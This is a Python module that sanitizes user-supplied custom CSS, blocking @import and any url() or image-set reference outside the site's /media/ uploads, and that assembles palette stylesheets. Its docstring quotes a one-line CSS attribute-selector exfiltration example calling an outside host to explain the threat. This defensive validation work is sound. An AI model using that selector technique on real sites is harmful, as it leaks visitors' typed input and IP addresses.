"""Custom CSS: the checks every stored stylesheet passes, and stylesheet assembly.

Managers write site and theme CSS; members may write personal CSS. Each is
served as its own stylesheet (never inlined into HTML), so the risks left are
loading other resources and leaking page contents through them: a selector such
as `input[value^=a] { background: url(https://elsewhere/a) }` tells another host
what a visitor typed and their IP. So nothing may load from outside this site:

- no `@import` (it can name a URL as a bare string);
- `url()`, `src()` and the string arguments of `image-set()` must point at an
  uploaded file under `/media/`, at `data:`, or at a fragment (`#filter-id`).

The text is tokenized by tinycss2, which undoes CSS escapes, so `\\75 rl(` and
`@\\69mport` are seen for what they are.
"""

from __future__ import annotations

import re

import tinycss2
from tinycss2 import ast

MAX_CSS_BYTES = 100 * 1024
# Files a stylesheet may load: uploaded assets, logo, favicon and sign-in background.
LOCAL_URL = re.compile(r"^/media/(?:asset|logo|favicon|background)-[0-9a-f]{16}\.[a-z0-9]{2,5}$")
BLOCKED_AT_RULES = {"import", "namespace"}
URL_FUNCTIONS = {"url", "src"}
# Functions whose string arguments are URLs.
IMAGE_FUNCTIONS = {"image-set", "-webkit-image-set", "image", "cross-fade"}


class CssRejected(ValueError):
    pass


def _where(node: ast.Node) -> str:
    return f"line {node.source_line}, column {node.source_column}"


def _check_url(value: str, node: ast.Node) -> None:
    value = value.strip()
    if value.startswith("#") or value.lower().startswith("data:") or LOCAL_URL.match(value):
        return
    raise CssRejected(
        f"{_where(node)}: url({value!r}) is not allowed. Upload the file under "
        "Settings → Themes and CSS → Files for CSS and use its /media/ address."
    )


def _walk(nodes) -> None:
    for node in nodes or ():
        match node:
            case ast.ParseError():
                raise CssRejected(f"{_where(node)}: {node.message}")
            case ast.AtRule() if node.lower_at_keyword in BLOCKED_AT_RULES:
                raise CssRejected(f"{_where(node)}: @{node.lower_at_keyword} is not allowed.")
            case ast.AtKeywordToken() if node.lower_value in BLOCKED_AT_RULES:
                raise CssRejected(f"{_where(node)}: @{node.lower_value} is not allowed.")
            case ast.URLToken():
                _check_url(node.value, node)
            case ast.FunctionBlock() if node.lower_name in URL_FUNCTIONS:
                args = [a for a in node.arguments if a.type not in ("whitespace", "comment")]
                if not args or not isinstance(args[0], ast.StringToken):
                    raise CssRejected(f"{_where(node)}: {node.lower_name}() needs an address.")
                _check_url(args[0].value, node)
                _walk(args[1:])
            case ast.FunctionBlock() if node.lower_name in IMAGE_FUNCTIONS:
                for arg in node.arguments:
                    if isinstance(arg, ast.StringToken):
                        _check_url(arg.value, arg)
                _walk(node.arguments)
            case ast.FunctionBlock():
                _walk(node.arguments)
            case ast.QualifiedRule() | ast.AtRule():
                _walk(node.prelude)
                _walk(node.content)
            case ast.SquareBracketsBlock() | ast.ParenthesesBlock() | ast.CurlyBracketsBlock():
                _walk(node.content)


def check_css(text: str | None) -> str:
    """Return the CSS to store ("" for none), or raise CssRejected with a reason."""
    text = (text or "").replace("\r\n", "\n").strip()
    if len(text.encode()) > MAX_CSS_BYTES:
        raise CssRejected(f"CSS must be at most {MAX_CSS_BYTES // 1024} KB.")
    if "\x00" in text:
        raise CssRejected("CSS may not contain NUL characters.")
    _walk(tinycss2.parse_stylesheet(text, skip_comments=True, skip_whitespace=True))
    return text


ACCENT_TOKENS = ("accent", "accent-text")
BUTTON_TOKENS = ("button", "button-text")


def palette_css(palette: dict | None) -> str:
    """`:root` overrides for the -light/-dark tokens in app.css. Values are pre-validated hex.

    Buttons got their own tokens after palettes were already stored. A scheme that
    sets an accent token but no button token keeps its buttons in its accent, as
    before (lib/palette.ts and lib/sheets.ts apply the same rule).
    """
    lines = []
    for scheme in ("light", "dark"):
        colors = (palette or {}).get(scheme) or {}
        lines += [f"  --{token}-{scheme}: {color};" for token, color in sorted(colors.items())]
        if any(t in colors for t in ACCENT_TOKENS) and not any(t in colors for t in BUTTON_TOKENS):
            lines += [
                f"  --{button}-{scheme}: var(--{accent}-{scheme});"
                for button, accent in zip(BUTTON_TOKENS, ACCENT_TOKENS, strict=True)
            ]
    return ":root {\n" + "\n".join(lines) + "\n}\n" if lines else ""
